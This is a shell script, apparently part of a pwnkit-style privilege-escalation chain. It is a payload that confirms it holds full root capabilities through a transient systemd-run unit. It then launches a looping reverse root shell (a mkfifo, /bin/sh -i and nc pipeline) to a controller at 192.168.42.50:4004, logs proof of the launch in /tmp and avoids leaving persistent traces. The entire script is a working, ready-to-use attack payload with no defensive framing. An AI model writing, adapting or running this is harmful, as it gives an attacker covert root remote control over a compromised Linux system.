#!/bin/sh
# pivot-channel.sh — pwnkit /tmp/.pkroot payload. Stands up the persistent UPTIME root-channel (user priority 2):
# guard on full caps (checked INLINE via a transient systemd-run unit — no prior-fire file needed) →
# systemd-run a TRANSIENT full-caps reverse shell to Pi:4004. No /etc, no boot unit, no authorized_keys;
# gone on reboot; teardown via /tmp/.fcstop. Inline check lets run-channel work without a prior run-fullcaps. Logs to
# /tmp/pk_proof.txt so the driver sees the launch result; then exits (systemd-run detached the loop).
set -u
P=/tmp/pk_proof.txt; echo "=== root-channel launch $(date 2>/dev/null) ===" > "$P"; chmod 666 "$P" 2>/dev/null
rm -f /tmp/.fcstop 2>/dev/null
# check full caps INLINE: a fresh transient unit inherits PID1's full CapBnd (the premise the whole chain
# rests on). No dependency on a prior fire's file -> WARM works from a cold boot, nothing persisted.
CE=$(systemd-run --wait --pipe /bin/sh -c 'grep ^CapEff /proc/self/status' 2>/dev/null | awk '{print $2}' | tr -d ' \t\r')
# fallback (if --pipe capture is unavailable): a prior fire's proof, if one ran this boot
[ -n "$CE" ] || CE=$(awk -F: '/CapEff/{gsub(/[ \t]/,"",$2);print $2}' /tmp/mbtk_fc/fc_caps.txt 2>/dev/null)
echo "inline CapEff=[$CE]" >> "$P"
case "$CE" in ''|*[!0-9a-fA-F]*) CE="" ;; esac   # must be pure hex, or `$(( 0x$CE … ))` aborts the script
if [ -n "$CE" ] && [ $(( 0x$CE & 0x100000002 )) -eq $(( 0x100000002 )) ]; then
  echo "[root-channel] FULL CAPS confirmed (CapEff=$CE) -> standing up transient uptime channel to Pi:4004" >> "$P"
  systemd-run --unit=root-channel sh -c 'while [ ! -f /tmp/.fcstop ]; do rm -f /tmp/.fcf; mkfifo /tmp/.fcf; cat /tmp/.fcf | /bin/sh -i 2>&1 | nc 192.168.42.50 4004 > /tmp/.fcf; sleep 5; done' >> "$P" 2>&1 \
    || systemd-run sh -c 'while [ ! -f /tmp/.fcstop ]; do rm -f /tmp/.fcf; mkfifo /tmp/.fcf; cat /tmp/.fcf | /bin/sh -i 2>&1 | nc 192.168.42.50 4004 > /tmp/.fcf; sleep 5; done' >> "$P" 2>&1
  echo "[root-channel] systemd-run rc=$? — channel dialing Pi:4004 (retry loop); Pi controller catches it" >> "$P"
else
  echo "[root-channel] full caps NOT confirmed (CapEff=$CE) — NOT launching (fall back to non-persistent bind)" >> "$P"
fi
echo ROOTCHAN_DONE
